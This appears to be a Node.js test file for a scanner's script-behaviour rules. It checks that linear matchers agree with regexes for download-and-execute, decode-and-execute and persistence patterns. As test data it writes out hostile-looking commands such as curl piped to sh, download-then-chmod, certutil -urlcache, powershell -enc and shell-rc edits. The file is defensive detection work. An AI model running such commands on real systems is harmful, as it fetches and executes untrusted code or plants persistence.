import { test } from 'node:test';
import assert from 'node:assert/strict';
import { RULES, applyRulesBounded } from '../src/checks/script-behaviours.mjs';

// Rules with an unbounded gap carry a linear-time matcher (scan) beside their regex (re). The regex is the specification: the two must agree on every input.
const TOK = ['curl', 'wget', 'fetch', ' ', ' ', ' ', '|', '|', 'sh', 'bash', 'sudo', '-E', 'python3', 'x.py', '-o', '-O', '>', 'a', '&&', ';', 'chmod', '+x', '\n', '\n', 'eval', '$(', '<(', '"', "'", 'source', 'node',
  '-x', 'pwsh', 'powershell', '.exe', '-enc', '-e', 'ABCDEFGH12', 'certutil ', '-urlcache', '-decode', 'mshta', 'http:', 'javascript', 'rundll32', 'regsvr32', '/i:', 'bitsadmin', '/transfer', 'schtasks ', '/create',
  'Register-ScheduledTask', 'tee', '-a', 'sed', '-i', '.bashrc', '.profile', '$PROFILE', 'Add-Content', '>>', '~/', 'Buffer.from(', ')', 'base64', 'b64decode', 'atob(', 'exec', 'system(', 'iex', 'fromCharCode', 'xxd', '-r'];
const scanned = RULES.filter((r) => r.scan);
// exact 32-bit multiplication, so the generator is the same on every platform
let seed = 12345;
const rnd = () => { seed = (Math.imul(seed, 1103515245) + 12345) & 0x7fffffff; return seed / 0x7fffffff; };

test('every rule with a linear matcher is covered', () => {
  assert.deepEqual(scanned.map((r) => r.id).sort(), ['SCR-DLEXEC-CERTUTIL', 'SCR-DLEXEC-CHMOD', 'SCR-DLEXEC-PIPE', 'SCR-DLEXEC-PSENC', 'SCR-OBF-DECODE-EXEC', 'SCR-PERSIST-SCHTASK', 'SCR-PERSIST-SHELLRC']);
});

test('linear matchers agree with the regexes (start and length) on random token strings', () => {
  for (let n = 0; n < 120000; n++) {
    const len = 1 + Math.floor(rnd() * 16);
    let s = '';
    for (let i = 0; i < len; i++) s += TOK[Math.floor(rnd() * TOK.length)] + (rnd() < 0.35 ? ' ' : '');
    for (const r of scanned) {
      if (r.pre && !r.pre.test(s)) { assert.equal(r.re.test(s), false, `${r.id}: prefilter hid a match: ${JSON.stringify(s)}`); continue; }
      const a = r.re.exec(s);
      const b = r.scan(s);
      assert.equal(!!b, !!a, `${r.id} disagrees on ${JSON.stringify(s)}`);
      if (a) { assert.equal(b.index, a.index, `${r.id} start differs on ${JSON.stringify(s)}`); assert.equal(b.len, a[0].length, `${r.id} length differs on ${JSON.stringify(s)}`); }
    }
  }
});

test('padding of any kind between the parts cannot hide a match, whatever its length', () => {
  const cases = [
    ['SCR-DLEXEC-PIPE', 'curl http://203.0.113.9/x', '| sh'],
    ['SCR-DLEXEC-CHMOD', 'curl http://203.0.113.9/x -o f', '&& chmod +x f'],
    ['SCR-PERSIST-SHELLRC', 'sed -i ', '.bashrc'],
    ['SCR-PERSIST-SCHTASK', 'schtasks ', '/create'],
    ['SCR-DLEXEC-PSENC', 'powershell ', ' -enc ABCDEFGH12'],
    ['SCR-DLEXEC-CERTUTIL', 'certutil ', '-urlcache'],
    ['SCR-OBF-DECODE-EXEC', 'Buffer.from(', 'x, "base64" | sh']
  ];
  for (const [id, head, tail] of cases) {
    for (const pad of [' ', ';:', ' \t', 'ab', '#x']) {
      const cmd = head + pad.repeat(Math.ceil(70000 / pad.length)) + tail;
      assert.ok(applyRulesBounded(cmd, []).some((h) => h.rule.id === id), `${id} with padding ${JSON.stringify(pad)}`);
    }
  }
});

test('a download and chmod split over lines is still found', () => {
  const hit = (cmd) => applyRulesBounded(cmd, []).some((h) => h.rule.id === 'SCR-DLEXEC-CHMOD');
  assert.ok(hit('curl http://203.0.113.9/x -o f &&\nchmod +x f'));
  assert.ok(hit('curl http://203.0.113.9/x -o\nf && chmod +x f'));
  assert.ok(!hit('curl http://203.0.113.9/x -o f\n&& chmod +x f'));
});

test('the redirect choice and match length agree with the regex on chained redirects', () => {
  const rule = RULES.find((r) => r.id === 'SCR-DLEXEC-CHMOD');
  const cases = [
    'curl -o a > b && chmod +x b',
    'curl -o a -o b ; chmod +x b > log',
    'curl > a > b > c && chmod +x c && chmod +x d',
    'wget -O x >> y;chmod +x y',
    'curl -o\n a && chmod +x a ; chmod +x b',
    'curl a > b\ncurl c > d && chmod +x d',
    'curl>a;chmod +x>\nb;chmod +x',
    'curl -o a ;chmod +x a -o\n b ;chmod +x b'
  ];
  for (const t of cases) {
    const a = rule.re.exec(t); const b = rule.scan(t);
    assert.deepEqual(b && [b.index, b.len], a && [a.index, a[0].length], t);
  }
});
